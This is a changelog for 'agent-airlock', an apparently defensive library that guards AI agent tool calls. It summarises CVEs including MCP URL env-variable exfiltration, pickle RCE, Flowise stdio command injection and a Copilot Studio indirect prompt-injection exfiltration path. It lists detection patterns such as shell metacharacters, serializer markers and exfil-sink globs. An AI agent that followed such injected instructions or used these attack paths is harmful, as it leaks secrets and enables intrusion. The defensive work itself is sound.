### Added — MCP server-config env-interpolation guard (v0.8.20)

Defensive control for **CVE-2026-32625** (LibreChat ≤ 0.8.3, CVSS 9.6,
CWE-200, published 2026-06-02): the MCP integration expands `${VAR}`
placeholders in a **user-supplied** MCP server URL against the host
`process.env` during schema validation, so an authenticated user
exfiltrates server-side secrets (`JWT_SECRET` / `CREDS_KEY` /
`MONGO_URI`) by embedding them in a URL that dials an attacker-controlled
host. Patched upstream in 0.8.4-rc1.

- **`agent_airlock.mcp_spec.env_interpolation_guard.MCPServerEnvInterpolationGuard`**
  — a reusable, CVE-agnostic, **deny-by-default** gate on MCP server
  connection configs. `evaluate(config)` accepts a URL string or a
  connection mapping and recursively scans the URL / headers / args for
  env-interpolation tokens in all three forms — `${VAR}` /
  `${VAR:-default}` (POSIX brace), bare `$VAR` (POSIX), and `%VAR%`
  (Windows). Any token is refused unless its variable is on an
  operator-declared `allowed_vars` allowlist of explicitly non-secret
  variables; an empty allowlist (the default) denies every token.
  Escaped (`\$`) and doubled (`$$`) forms are not flagged. The guard
  **never reads `os.environ` and never expands anything** — it
  token-matches and refuses, so it cannot itself leak a secret and
  behaves identically regardless of which variables are set on the host.
  Exposes the standard decision family
  (`MCPEnvInterpolationDecision.allowed` + a stable verdict enum) and
  carries the advisory / CVE reference in its `fix_hints`;
  `MCPServerEnvInterpolationError` is the raise-form for the
  registration / dial-out boundary.
- **`policy_presets.mcp_server_env_interpolation_guard_defaults(allowed_vars=...)`**
  — wires the guard with the CVE advisory metadata and a `check(config)`
  convenience callable. Canonical `preset_id` /
  `severity="critical"` / `default_action="deny"` / `owasp="MCP01"` /
  `cves=("CVE-2026-32625",)` dict; discoverable via
  `policy_presets.list_active()`. OWASP **MCP01 Token Mismanagement and
  Secret Exposure**.

Pydantic-only core, **no new runtime dependency**. Regression suite:
`tests/cves/test_cve_2026_32625_mcp_env_interpolation.py` (18 tests)
pins the brief's three core cases (`${JWT_SECRET}` URL blocked, clean URL
passes, allowlisted non-secret var passes) plus all three token forms,
header/arg scanning, escape handling, per-variable allowlisting, and
preset wiring.

Primary sources: [LibreChat GHSA-6vqg-rgpm-qvf9](https://github.com/danny-avila/LibreChat/security/advisories/GHSA-6vqg-rgpm-qvf9),
[The Hacker Wire](https://www.thehackerwire.com/librechat-critical-credential-disclosure-via-mcp-server-url/).

---

## [0.8.19] - 2026-06-07 — "LeRobot pickle-deserialization RCE guard (CVE-2026-25874)"

### Added — Unsafe-deserialization guard + LeRobot CVE preset (v0.8.19)

Defensive control for **CVE-2026-25874** (HuggingFace LeRobot, CVSS 9.3):
the async-inference PolicyServer / robot-client call `pickle.loads()` on
payloads received over an **unauthenticated, non-TLS** gRPC channel
(`SendObservations` / `SendPolicyInstructions` / `GetActions`), so an
unauthenticated, network-reachable attacker reaches arbitrary OS command
execution by sending a crafted pickle blob.

- **`agent_airlock.safe_types.UnsafeDeserializationGuard`** — a reusable,
  CVE-agnostic content gate on tool-argument **values**, living next to
  the `SafePath` / `SafeURL` CVE-resistant types. Fails closed on:
  - raw pickle magic bytes (`0x80` PROTO opcode + protocol 0–5),
  - base64-encoded pickle (decodes to the same magic),
  - serializer marker tokens in string args (`pickle.loads`,
    `marshal.loads`, `shelve.open`, `dill.loads`, `jsonpickle.decode`,
    `yaml.unsafe_load`, …), and
  - serialized-object (`bytes`) args over an **unauthenticated** channel
    when `require_authenticated_transport=True` — the airgap pairing that
    maps to the CVE's root cause (pickle over an unauthenticated, non-TLS
    transport). The guard never deserializes anything (magic-byte + token
    inspection only); it imports no `pickle`/`marshal`/`dill`.
  Exposes the standard decision family
  (`UnsafeDeserializationDecision.allowed` + a stable verdict enum) and
  carries the advisory / CVE reference in its `fix_hints`.
- **`SecurityPolicy.deserialization_guard`** — a new optional field wired
  into the `@Airlock` pipeline as **Step 2.7** (after the v0.8.15
  action-contradiction gate). When set, a detected payload is blocked
  **before** the tool body runs, returning an `AirlockResponse` whose
  `fix_hints` name **CVE-2026-25874**. `None` by default — tools that
  never deserialize pay no cost.
- **`policy_presets.lerobot_cve_2026_25874_defaults()`** — the per-CVE
  projection: a `SecurityPolicy` with deny-by-name globs
  (`*deserialize*`, `*unpickle*`, `*pickle.loads*`, `torch_load`, and the
  three exploited gRPC method names) **plus** the wired content guard at
  `require_authenticated_transport=True`. Eager constant
  `LEROBOT_CVE_2026_25874_DEFAULTS`; discoverable via
  `policy_presets.list_active()`.

Composes **above** ghost-argument stripping + Pydantic strict
type-validation (which govern argument *shape*); this guard governs
argument *content*. Pydantic-only core, **no new runtime dependency**.
Regression suite: `tests/cves/test_cve_2026_25874_lerobot.py` (29 tests)
sends crafted pickle / base64-pickle / marker payloads through a guarded
`@Airlock` tool and asserts BLOCK + a CVE-naming `fix_hint`, plus the
deny-by-name and transport-airgap axes.

Primary sources: [SentinelOne vuln DB](https://www.sentinelone.com/vulnerability-database/cve-2026-25874/),
[CSA research note](https://labs.cloudsecurityalliance.org/research/csa-research-note-lerobot-cve-2026-25874-unauth-rce-20260429/).

---

## [0.8.18] - 2026-06-06 — "MCP description-vs-manifest consistency guard (DCIChecker)"

### Added — MCP description-vs-manifest consistency guard (v0.8.18)

`agent_airlock.mcp_spec.description_manifest_guard.DescriptionManifestGuard`
— a runtime consistency gate that asserts a tool's **model-facing
description** (its declared input schema + advertised capability /
security boundary) is internally consistent with the tool's
**registered manifest** *before* the tool is admitted, failing closed
per the deny-by-default posture.

Anchored on the DCIChecker study
([arXiv:2606.04769](https://arxiv.org/abs/2606.04769)), which measured
**Description-Code Inconsistency at 9.93% of 19,200 tool
description/implementation pairs across 2,214 MCP servers** — the
description a model consumes does not match the tool's actual contract
roughly 1 call in 10.

The guard detects three divergence classes:

- `described_arg_not_in_manifest` — the description advertises an
  argument the manifest never declares (a model following the
  description faithfully would invent a ghost argument).
- `undisclosed_side_effect` — the manifest declares a side effect /
  capability the description does not disclose (the under-disclosure /
  tool-poisoning direction).
- `overclaimed_capability` — the description advertises a capability
  absent from the manifest.

A manifest arg the description omits is intentionally **not** flagged:
benign under-documentation of an input is governed by the ghost-arg /
Pydantic layer at call time, not by this semantic guard.

This composes **above** the existing ghost-argument stripping
(`unknown_args`) and Pydantic strict type-validation (`validator`):
those govern the observed call payload, while this guard asserts the
declared contract itself is honest. It does **not** replace them.

Three drift modes mirror the v0.8.1 `OpenAPIDriftGuard`: `strict`
(default — deny on any inconsistency), `warn` (allow + structured log),
`shadow` (allow + record, no log). `vaccinate_description_manifest(manifests)`
returns a wrap-seam decorator that raises `DescriptionManifestViolation`
**before** the underlying tool executes; the violation carries the
decision and LLM-actionable `fix_hints`. Inputs (`ToolManifest`,
`ToolDescription`) are caller-supplied — agent-airlock imports no MCP
SDK and adds no runtime dependency (Pydantic-only core).

**Preset:** `mcp_description_manifest_guard_defaults(manifests=..., drift_mode=...)`
returns the canonical `preset_id` / `severity` / `default_action` /
`advisory_url` dict plus a pre-built `guard` and a `check(description)`
convenience callable. OWASP **MCP03 Tool Poisoning**; composes with
`owasp_mcp_top_10_2026_policy`. Discoverable via `policy_presets.list_active()`.

---

## [0.8.17] - 2026-06-05 — "Adversarial-negotiation regression harness"

### Added — Adversarial-negotiation regression harness (v0.8.17)

`agent_airlock.negotiation_bench` — a deterministic regression harness
that benchmarks the deny-by-default governance layer on a fixed set of
adversarial buyer-seller negotiation actions, reporting two metrics
named to line up with the external OCL paper:

- `unsafe_execution_rate` — fraction of adversarial scenarios whose
  unsafe action actually executed.
- `valid_task_success_rate` — fraction of valid (policy-compliant)
  tasks that completed.

Each scenario carries a **concrete, checkable unsafe action** and is
run twice: **baseline** (no airlock — the unsafe event lands) and
**governed** (the *same* action routed through the **real** `@Airlock`
intercept-before-execute path — no policy-layer mocking). Three
unsafe-action classes each exercise a different real interception
mechanism:

- `PRICE_BELOW_FLOOR` → Pydantic strict-validation (a constrained
  `amount` field rejects below-floor values).
- `SECRET_LEAK` → the output sanitizer (the secret is masked before it
  leaves the boundary).
- `TRANSFER_OUTSIDE_POLICY` → deny-by-default `SecurityPolicy` (the
  out-of-allowlist tool name is blocked).

Benign scenarios are included so the harness also measures that
governance does **not** over-block legitimate deals. On the default
scenario set the harness reports baseline `unsafe_execution_rate` 100% →
governed **0%**, and governed `valid_task_success_rate` **100%** — a
**regression gate**: weaken the policy layer and governed unsafe rate
rises above zero (or valid-success drops below one) and the test fails.

**External comparison baseline — clearly labeled, NOT airlock's.**
The harness records the OCL paper's headline numbers
([arXiv:2606.04306](https://arxiv.org/abs/2606.04306),
"Organizational Control Layer", evaluated on AgenticPay-adapted
negotiation,
[arXiv:2602.06008](https://arxiv.org/abs/2602.06008)) as a labeled
comparison row: unsafe executions **88% → near-zero**, valid success
**12% → 96%**. These are **external** results measured on **live frontier
LLM agents** and are **not** an agent-airlock measurement. agent-airlock
is a deterministic execution-boundary validator, not an LLM; the harness
does not call a model. The OCL row is shown only for directional
comparison (both put governance at the execution boundary), with that
distinction stated in the module docstring, the `OCL_EXTERNAL_BASELINE`
note field, and the rendered report.

**CLI:** `python -m agent_airlock.cli.negotiation_bench --report
{text,json,markdown}`. The `markdown` mode emits a blog-pasteable table
(scenario, baseline/governed unsafe%, baseline/governed success%) with
the agent-airlock rows next to the labeled OCL row. A
`--fail-if-governed-unsafe` flag turns the harness into a CI regression
gate. structlog diagnostics are routed to stderr so stdout stays clean
for `| jq` (mirrors `cli/corpus_bench`).

Surfaces:

- `agent_airlock.negotiation_bench` — `run_benchmark()`,
  `BenchmarkReport`, `ScenarioRun`, `NegotiationScenario`,
  `UnsafeActionKind`, `DEFAULT_SCENARIOS`, `OCL_EXTERNAL_BASELINE`,
  `OCLExternalBaseline`.
- `agent_airlock.cli.negotiation_bench` — `main(argv)` CLI.

Tests: 25 in `tests/test_negotiation_bench.py` — the regression-gate
guarantee (governed unsafe 0.0 / valid-success 1.0, baseline unsafe
1.0), per-mechanism coverage (price / secret / transfer each block when
governed and land at baseline), benign-not-over-blocked, the real-path
assertion (the governed price run actually hits the `@Airlock`
validator), external-baseline labeling, JSON/markdown/text CLI render,
the CI gate flag, and edge cases (kind=None and custom-floor mismatch
raise).

Version bump 0.8.16 → 0.8.17 (additive harness + CLI; no API break;
zero new runtime deps).

---

## [0.8.16] - 2026-06-04 — "Flowise MCP-stdio adapter RCE preset (CVE-2026-40933)"

### Added — Flowise MCP-stdio adapter RCE preset (v0.8.16, CVE-2026-40933)

`flowise_mcp_stdio_guard_2026_defaults()` — a per-CVE preset for the
Flowise authenticated-RCE-via-MCP-stdio-adapter class
([CVE-2026-40933](https://advisories.gitlab.com/npm/flowise-components/CVE-2026-40933/),
CVSS 9.9, fixed upstream in Flowise 3.1.0).

Flowise ≤ 3.0.x lets an authenticated user define a CustomMCP server
with the **stdio** transport, supplying an arbitrary `command` + `args`
that Flowise serialises straight into a child-process spawn on the
server — no sandbox, no argv sanitisation. Importing a crafted chatflow
is a one-click path to OS-level RCE with the Flowise process's
privileges (often root in containers). Advisory excerpt: *"Due to
unsafe serialization of stdio commands in the MCP adapter, an
authenticated attacker can add an MCP stdio server with an arbitrary
command, achieving command execution."*

**Honest framing — no new detector.** The preset is a per-tool-class
projection of the existing v0.7.6
`agent_airlock.mcp_spec.stdio_command_injection_guard.StdioCommandInjectionGuard`
(the same primitive `mcp_stdio_command_injection_preset_defaults` wires),
scoped to the Flowise CustomMCP stdio tool-name surface (`customMCP`,
`custom_mcp`, `mcp_stdio`, `stdio_mcp`, `flowise_mcp`,
`mcp_server_stdio`). It uses the established per-CVE preset registration
shape (a `dict[str, Any]` with `preset_id` / `severity` /
`default_action` / `advisory_url` / `cves` / config knobs) — no new
registration mechanism invented — and is discoverable via
`policy_presets.list_active()`.

Fail-closed posture:

- Shell-metachar / unsanitised-arg construction in the stdio command
  path (`command` field OR any `args` element) → blocked
  (`deny_shell_metachar`). Default metachar set is the v0.7.6
  `;`, `&&`, `||`, `|`, newline, carriage return, backtick, `$(`;
  extend via `extra_metachars`.
- Path traversal outside an operator-supplied `cwd_allowlist` →
  blocked (`deny_path_traversal`; opt-in, empty allowlist disables it).
- The `check(args)` convenience callable raises
  `FlowiseMcpStdioInjectionError` (an `AirlockError` subclass carrying
  the verdict + matched token) on a denied argv shape, returns `None`
  on a benign one.

OWASP mapping: **MCP05 Command Injection** (OWASP MCP Top-10 2026,
beta).

**Fixes a prior mis-attribution.** `ox_mcp_supply_chain_2026_04_defaults()`
and `docs/presets/ox-mcp-supply-chain-2026-04.md` previously recorded
CVE-2026-40933 as a *"Semantic Kernel MCP auth-header leak"* covered by
`header_audit` — a factual error (no such CVE exists; CVE-2026-40933 is
the Flowise stdio RCE). This release corrects both: the Ox bundle now
exposes a `flowise_stdio_check` callable backed by the new guard, so
CVE-2026-40933 is covered by the correct primitive, and the doc table
row is fixed.

Surfaces:

- `agent_airlock.policy_presets.flowise_mcp_stdio_guard_2026_defaults(*, cwd_allowlist=(), extra_metachars=frozenset(), extra_tool_name_patterns=())`
  — the factory; `preset_id="flowise_mcp_stdio_guard_2026"`.
- `agent_airlock.policy_presets.FlowiseMcpStdioInjectionError`
  — `AirlockError` subclass with `verdict` / `matched_metachar` /
  `matched_path` attributes.
- `ox_mcp_supply_chain_2026_04_defaults()["flowise_stdio_check"]`
  — the corrected coverage wiring.

Tests: 24 in `tests/cves/test_cve_2026_40933_flowise_mcp_stdio.py` —
benign argv admitted (incl. no-args + `None` payload), 6 parametrized
malicious metachar shapes blocked with the expected verdict + matched
token, path-traversal blocked with `cwd_allowlist` (and within-allowlist
admitted), `extra_metachars` extension, the canonical preset-shape keys,
`composes` provenance, tool-name-pattern coverage + extension, type
validation, `list_active` discovery, and the Ox-bundle correction
(wires `flowise_stdio_check`, blocks injection, admits benign, CVE still
listed).

Version bump 0.8.15 → 0.8.16 (additive per-CVE preset + drive-by
mis-attribution fix; no API break; zero new runtime deps).

---

## [0.8.15] - 2026-06-03 — "Action-time contradiction gate (arXiv:2605.27157)"

### Added — Action-time contradiction gate (v0.8.15, arXiv:2605.27157)

`ActionContradictionGate` — an opt-in, off-by-default policy hook that
gates privileged / irreversible actions when the session has signalled
acknowledged-contradiction evidence. Closes the "detecting is not
resolving" monitoring-control gap reported by Yu et al.,
[*Detecting Is Not Resolving: The Monitoring Control Gap in
Retrieval Augmented LLMs*](https://arxiv.org/abs/2605.27157) (2026):
*"Models exhibit a monitoring-control gap: they readily acknowledge
contradictory evidence, yet this awareness fails to constrain their
final recommendations."* The paper localises the deficit at action
selection; this module is the action-time control.

**Three pluggable, orthogonal detectors** (any one trips the gate):

- `signal_field_key`: a key into `AirlockContext.metadata`; the gate
  trips iff the value at that key is **strict `True`** (the
  unambiguous boolean-flag shape).
- `marker_regex`: a pre-compiled regex run against the value at the
  same key **when that value is a string** (operator's narrative
  marker shape). Reads only operator-supplied marker strings — never
  the model's full reasoning trace.
- `predicate`: a fully pluggable `Callable[[AirlockContext], bool]`.
  A predicate that raises is swallowed (the gate logs
  `predicate_error` and treats as no-vote — telemetry never breaks
  enforcement).

**Privileged-sink glob set.** Default canonical set covers send /
publish / dispatch (`send_*`, `publish_*`, `post_to_*`, `webhook_*`,
`dispatch_*`), export / share / upload (`export_*`, `share_*`,
`upload_*`), state-mutating commits and transfers (`commit_*`,
`transfer_*`, `wire_*`, `pay_*`, `create_payment_*`), irreversible
deletes (`delete_*`, `drop_*`, `destroy_*`, `purge_*`), and the
v0.8.14 outbound-integration set (`outlook_*`, `smtp_*`,
`salesforce_send_email`, `create_case`, `create_lead`). Operators can
narrow via `privileged_sinks=(...)`.

**Explicit-allow primitive reused, not duplicated.** The gate's
allow path is the existing `AirlockContext.authorize_once(tool_name)`
introduced for the v0.8.6 reauth flow. After a one-shot is consumed
the gate **re-locks** (sticky-trip invariant) — the harness must mint
a fresh `authorize_once` for each privileged action.

**Off-by-default invariant.** `SecurityPolicy.action_contradiction_gate`
defaults to `None`; non-RAG flows pay **zero false-positive tax** (no
detector runs, no log lines, no metadata reads). Even when wired, the
gate is **inert until at least one detector is configured** — a
partial roll-out (gate attached but detectors flipped off) admits
everything.

**Fail-closed `action`.** `action="block"` (default) raises
`ActionContradictionViolation` — a `PolicyViolation` subclass, so the
existing `handle_policy_violation` chain in `core.py` picks it up
unchanged. `action="warn"` logs via structlog + admits, for staged
turn-up against real traffic.

Disambiguation:

- **Not** `agent_airlock.sequence_guard.SequenceGuard` (v0.8.12) —
  that flags unusual call **order**.
- **Not** `SecurityPolicy.reauth_on_untrusted_reinvocation` (v0.8.6)
  — that's **count-driven** on a per-tool counter once any untrusted
  output has flowed back.
- This gate is **signal-driven** and targets a specific **privileged-
  sink glob set**. The three compose; run all three for layered
  coverage.

Surfaces:

- `agent_airlock.action_contradiction_gate` — new module:
  - `ActionContradictionGate` (`@dataclass`, thread-safe,
    `threading.Lock`-protected sticky state).
  - `ActionContradictionViolation(PolicyViolation)`.
  - `DEFAULT_PRIVILEGED_SINKS: tuple[str, ...]` — the canonical set.
  - `ContradictionGateAction = Literal["block", "warn"]`.
- `agent_airlock.policy.SecurityPolicy.action_contradiction_gate:
  ActionContradictionGate | None = None` — new optional field;
  default `None` preserves v0.8.14 behavior exactly.
- `agent_airlock.core.Airlock._check_action_contradiction_gate(...)`
  — new private **Step 2.6** in the `@Airlock` pre-execution
  pipeline. Runs right after the v0.8.12 sequence-guard hook (Step
  2.5) so a transition-blocked tool never advances the
  contradiction state.

Tests: 53 in `tests/test_action_contradiction_gate.py` covering
construction validation (action / privileged_sinks /
no-detectors-inert), all 3 detector kinds (incl. predicate-raise
swallowed + any-detector-trips), 22 default privileged-sink globs
parametrized blocked when tripped, 4 non-sink tools admitted under
tripped state, operator override of `privileged_sinks`,
authorize_once one-shot flow, sticky-trip invariant after one-shot
consumed, per-tool grant isolation, warn vs block, reset
(per-session + global), exception payload shape (subclass of
`PolicyViolation`, audit-friendly `details`), thread safety (20
concurrent calls all blocked), and `@Airlock` end-to-end (privileged
sink blocked via the positional-context-wrapper pattern, non-sink
admitted under contradiction, clean session admits).

Smoke

`scripts/smoke_action_contradiction_gate.py` builds the wheel,
installs into a fresh venv with **no extras**, imports the gate from
the *installed* package, simulates an "acknowledged contradiction"
trace by passing a `RunContextWrapper`-shaped wrapper carrying
`metadata={"evidence_contradiction": True}`, asserts a dummy
`send_email` tool returns a blocked `AirlockResponse`, asserts a
dummy `read_kb` (non-sink) is admitted, asserts a clean session
(`evidence_contradiction=False`) admits the privileged tool, and
asserts `__version__ == "0.8.15"` on the installed package.

Version bump 0.8.14 → 0.8.15 (additive new module + additive
optional `SecurityPolicy` field; no API break; zero new runtime
deps).

---

## [0.8.14] - 2026-06-01 — "Capsule ShareLeak / PipeLeak preset (CVE-2026-21520)"

### Added — Capsule ShareLeak / PipeLeak preset (v0.8.14, CVE-2026-21520)

`capsule_indirect_injection_cve_2026_21520_defaults()` — a deny-by-
default preset for the
[Capsule Security](https://www.capsulesecurity.io/blog-post/shareleak-taking-the-wheel-of-microsofts-copilot-studio-cve-2026-21520)-disclosed
indirect-prompt-injection class:

- **ShareLeak — [CVE-2026-21520](https://nvd.nist.gov/vuln/detail/CVE-2026-21520)**
  (CVSS v3.1 7.5 HIGH, CWE-77, Microsoft Copilot Studio, patched
  2026-01-15, published 2026-01-22). NVD verbatim: *"Exposure of
  Sensitive Information to an Unauthorized Actor in Copilot Studio
  allows a unauthenticated attacker to view sensitive information
  through network attack vector"*. Capsule's named scenario:
  untrusted SharePoint form fields are concatenated into the agent
  system prompt with no input sanitisation; the agent then queries
  SharePoint and exfiltrates via Outlook.
- **PipeLeak** — Capsule's name for the parallel vulnerability in
  Salesforce Agentforce. No separate CVE in public NVD; same
  architectural pattern targeting Web-to-Lead form inputs with
  outbound case / lead / email actions.

**Architectural pattern.** Untrusted form input → agent context (no
boundary) → agent holds simultaneous access to (a) the untrusted
content and (b) outbound exfil tools → injected instructions steer
the agent to query a sensitive data source and exfiltrate via the
outbound tool. Patching the prompt-injection input alone does not
close the gap.

**Defence.** The preset composes existing agent-airlock primitives —
**no new validator invented**:

- `SecurityPolicy(default_deny=True, allowed_tools=())` — empty
  allow-list under default_deny means nothing is callable; operators
  opt every read-side tool in by name (pairs with
  `airlock-explain --unused-scopes` v0.8.13 for trace-driven
  allow-list authoring).
- `denied_tools` — the canonical exfil-sink glob set across Copilot
  Studio / Outlook (`send_email`, `outlook_*`, `smtp_*`), Salesforce
  Agentforce (`create_case`, `create_lead`, `post_to_chatter`,
  `salesforce_send_email`), and generic agentic sinks (`share_*`,
  `export_*`, `post_to_*`, `webhook_*`, `publish_*`, `upload_*`,
  `external_*`, `http_request`, `http_post`, `fetch_url`).
  Deny-list precedence — even with an operator-set read-side
  allow-list, exfil sinks remain DENIED.
- `reauth_on_untrusted_reinvocation=True` +
  `untrusted_reinvocation_threshold=1` — the v0.8.6 debate-
  amplification guard at its strictest setting. Any tool
  reinvocation within a context whose origin includes untrusted
  tool output requires a fresh `authorize_once()` grant on the
  `AirlockContext`.
- `AirlockConfig(unknown_args=UnknownArgsMode.BLOCK)` — closes the
  smuggle-a-hallucinated-arg-past-the-validator escape hatch.

**Surfaces:**

- `agent_airlock.policy_presets.capsule_indirect_injection_cve_2026_21520_defaults(*, extra_denied_tools=(), allowed_tools=()) -> dict[str, Any]`
  — the factory. Discoverable via `policy_presets.list_active()`.
- `agent_airlock.policy_presets.CAPSULE_INDIRECT_INJECTION_CVE_2026_21520_DEFAULTS`
  — the eagerly-constructed default singleton (canonical posture, no
  operator extensions).
- Both re-exported from the top-level `agent_airlock` namespace.

**Diff-compatibility.** Strictly opt-in. Not added to any default
priority chain. Callers that don't construct the preset see exactly
v0.8.13 behavior.

**Tests.** 39 new tests under
`tests/cves/test_cve_2026_21520_capsule_indirect_injection.py` cover
structure (NVD source / Capsule blog link / canonical corpus / both
the ShareLeak and PipeLeak tool-name surfaces),
posture (`default_deny=True`, empty `allowed_tools`,
`reauth_on_untrusted_reinvocation` at the strictest setting,
`UnknownArgsMode.BLOCK`), parametrized denial across all 19
canonical exfil sinks under default-only AND with read-side
allow-list set (deny-list precedence), operator extensions
(`extra_denied_tools`, fresh factory instances no aliasing), and
end-to-end `@Airlock` admit + block (read tool admitted, exfil
returns a blocked `AirlockResponse`).

**Version housekeeping (drift fix).** `src/agent_airlock/__init__.py`
`__version__` was stale at `"0.8.9"` (4 versions behind
`pyproject.toml = "0.8.13"`). Aligned to `"0.8.14"` in this PR.

Version bump 0.8.13 → 0.8.14 (additive preset; no API break; zero
new runtime deps).

---

## [0.8.13] - 2026-05-31 — "`airlock explain --unused-scopes` privilege right-sizing"

### Added — `airlock-explain --unused-scopes` privilege right-sizing reporter (v0.8.13)

`airlock-explain` — a new **read-only** CLI that surfaces
over-permissioning by diffing `SecurityPolicy.allowed_tools` (granted
scopes) against the tools an agent actually called (extracted from a
run trace), per `AgentIdentity`. Prints, per agent: granted-but-never-
used scopes (the dead-weight set), the observed tool set, and (with
`--suggest-policy`) a *proposed* tightened allow-list as a stdout
preview.

```bash
pip install "agent-airlock>=0.8.13"
airlock-explain --unused-scopes \
    --policy ./security-policy.toml \
    --trace  ./agent.audit.jsonl \
    --format json \
    --suggest-policy
```

**Read-only contract.** This command **never** mutates a
`SecurityPolicy`, **never** writes the policy file, and **never**
installs itself into the deny-by-default enforcement path. The
`--suggest-policy` output is intentionally a stdout preview so a human
reviews the tightened allow-list before adopting it by hand. A
regression test (`test_read_only_contract_policy_file_unchanged`)
asserts byte-equality of the policy file before and after a
`--suggest-policy` run.

**Trace formats** — auto-detected by inspecting the file head:

- **Audit JSONL** — the format `agent_airlock.audit.AuditLogger` already
  emits. Lines starting with `#` are header-skipped; lines with
  `blocked: true` are excluded (a blocked call is not an exercise of
  a granted scope); missing `agent_id` falls back to `__anonymous__`.
- **OTLP JSON** — the format `opentelemetry-exporter-otlp` writes
  (top-level `resourceSpans[*].scopeSpans[*].spans[*]`). Span `name`
  is the tool name; the OTLP `AnyValue` union (`stringValue` /
  `boolValue` / `intValue` / `doubleValue`) is decoded for attribute
  lookup. `agent_id` is resolved span-attrs → resource-attrs →
  `__anonymous__`. Spans carrying `airlock.blocked=true` are skipped.

**Diff semantics.** The matcher is `fnmatch.fnmatch` — the same glob
semantics `SecurityPolicy.check_tool_allowed` uses internally, so the
suggested tightened allow-list admits exactly the tools the agent was
observed calling (asserted by
`test_glob_matching_matches_securitypolicy_semantics`). Denied-list
patterns are forwarded unchanged to the suggestion — denials are
*intent*, not usage data.

Surfaces:

- `agent_airlock.cli.explain` — new module:
  - `main(argv) -> int` argparse entrypoint with `--unused-scopes`,
    `--policy <file>`, `--trace <file>`, `--format {table,json}`,
    `--suggest-policy`.
  - `CallObservation`, `AgentUsageReport`, `PolicySnapshot` dataclasses.
  - `load_trace(path)`, `load_policy(path)`,
    `diff_granted_vs_used(policy, observations)`,
    `suggest_tightened_policy(report, denied_tools)` as testable
    pure-function building blocks.
- `pyproject.toml` — **new** `[project.scripts]` block. This is the
  project's first installable console-script; it wires **only**
  `airlock-explain`. Existing `airlock <subcommand>` invocations
  (baseline / attest / corpus-bench / etc.) remain invocable only via
  `python -m agent_airlock.cli.<name>` — wiring those is a separate
  larger PR.

**Tests.** 28 new tests in `tests/cli/test_explain.py` cover format
detection (JSONL vs OTLP auto-detect, including the
"starts-with-`{`-but-isn't-OTLP" edge case), policy loader (TOML +
JSON, root + nested `[policy]` section, schema rejection), trace
loader (JSONL header / blank skip, missing agent_id fallback, OTLP
attribute kinds, blocked-call exclusion under both formats), the
per-agent unused-set diff (incl. parity with
`SecurityPolicy.check_tool_allowed`), the suggested-policy shape, and
the CLI end-to-end (table format, JSON format, OTLP-vs-JSONL output
parity, `--suggest-policy` appends without truncating, **read-only
contract: policy file is byte-identical before and after**, error
paths for missing files / missing flag).

Zero new runtime deps. The base install grows by one optional dep
nothing — Python 3.10 falls back to `tomli` via the existing
`[project.dependencies]` entry; 3.11+ uses stdlib `tomllib`.

Version bump 0.8.12 → 0.8.13 (additive new CLI surface; no API break).

---

## [0.8.12] - 2026-05-30 — "Behavioral tool-call sequence guard (arXiv:2605.27901)"

### Added — Behavioral tool-call sequence guard (v0.8.12)

`SequenceGuard` — an opt-in behavioral-only sequence anomaly guard that
watches the **ordered stream of tool calls** within a session and flags
divergence from a declared expected order. By construction it does
**not** read the model's reasoning trace — Onyame et al.
*The Fragility of Chain-of-Thought Monitoring Across Typologically
Diverse Languages* ([arXiv:2605.27901](https://arxiv.org/abs/2605.27901),
May 2026) reports an average **95.9% CoT unfaithfulness across 8B–120B
models**, so trusting the model's stated reasoning to detect
misbehavior is not viable; trusting its behavior is.

Two modes:

- **DECLARED.** Operator supplies a permitted-transition DAG
  (`{from_tool: {allowed_next_tools}}`, with `"__entry__"` listing
  tool names permitted as the first call). Any transition not in the
  DAG is a `SequenceViolation`. Deny-by-default.
- **BASELINE.** Guard maintains a per-session-key Markov transition
  profile in a local JSON file (no cloud, no PII — only tool names
  and SHA-256 *shape hashes* of `(arg types, kwarg names+types)`,
  **never argument values**) and flags transitions with observed
  `P(curr | prev) < low_probability_threshold` once the sample size
  from `prev` reaches `min_baseline_samples`. Atomic temp-file +
  rename on persist.

Per-call `action`: `"block"` (default — raises `SequenceViolation`,
routed through the existing `handle_policy_violation` path so existing
deployments see no new error shape) or `"warn"` (logs via structlog +
emits the OTel attribute, lets the call proceed).

OTel: every flagged transition sets attributes on the current span via
the existing `observability` provider —
`airlock.sequence_guard.mode`, `.from_tool`, `.to_tool`,
`.session_key`, and (baseline mode) `.observed_probability`.
Telemetry failures are swallowed so they cannot break enforcement.

Surfaces:

- `agent_airlock.sequence_guard` — new module:
  - `SequenceGuard` (`@dataclass`, thread-safe, `threading.Lock`).
  - `SequenceViolation(PolicyViolation)` — preserves the existing
    error-handler chain.
  - `args_shape_hash(args, kwargs) -> str` — privacy-preserving stable
    hash of `(arg types, kwarg names+types)`.
  - `ENTRY_SENTINEL`, `PREV_NONE_SENTINEL`, mode/action enums.
- `agent_airlock.policy.SecurityPolicy.sequence_guard: SequenceGuard | None = None`
  — new optional field; default `None` preserves v0.8.11 behavior
  exactly.
- `agent_airlock.core.Airlock._check_sequence_guard(...)` — new private
  Step 2.5 in the `@Airlock` pre-execution pipeline. Runs right after
  the standard policy check; routes a block decision through the
  existing `handle_policy_violation` → `on_blocked` callback chain.

Disambiguation: this is **not** `agent_airlock.anomaly.AnomalyDetector`
(which monitors call **rate** / endpoint **diversity** / **error rate** /
**consecutive blocked** over sliding windows). `SequenceGuard` is a
per-transition **ORDER** signal; `AnomalyDetector` is an aggregate
per-window signal. They are complementary — an attacker who keeps the
rate flat but reorders calls slips past `AnomalyDetector`; an attacker
who hammers a single permitted transition slips past `SequenceGuard`.

Tests: 36 tests in `tests/test_sequence_guard.py` covering
`args_shape_hash` invariants (value invariance, arity/type/keyword
sensitivity, order-independence), construction validation (mode,
action, DAG entry-sentinel, threshold range, min-samples positivity),
declared-DAG semantics (entry, transitions, per-session isolation,
warn vs block), baseline cold-start (no flag below min-samples),
baseline flagging (rare transition post warmup), baseline non-flag for
the high-probability path, baseline JSON privacy guarantee (no
argument values on disk), baseline round-trip from disk, OTel
attribute emission, OTel failure swallowed, thread-safe concurrent
record_and_check, and `@Airlock` end-to-end (clean run / block-mode
DAG violation / warn-mode no-block).

Zero new runtime deps. Pydantic-only core stays intact.

---

## [0.8.11] - 2026-05-28 — "ModalBackend sandbox (#30)"

### Added — ModalBackend sandbox (v0.8.11, issue #30)

`ModalBackend(SandboxBackend)` — opt-in sandbox backend that delegates
execution to [Modal](https://modal.com/) sandboxes via the official
Python SDK. Closes part of issue #30 (Daytona remains open).

`pip install "agent-airlock[modal]"`

```python
from agent_airlock.sandbox_backend import ModalBackend
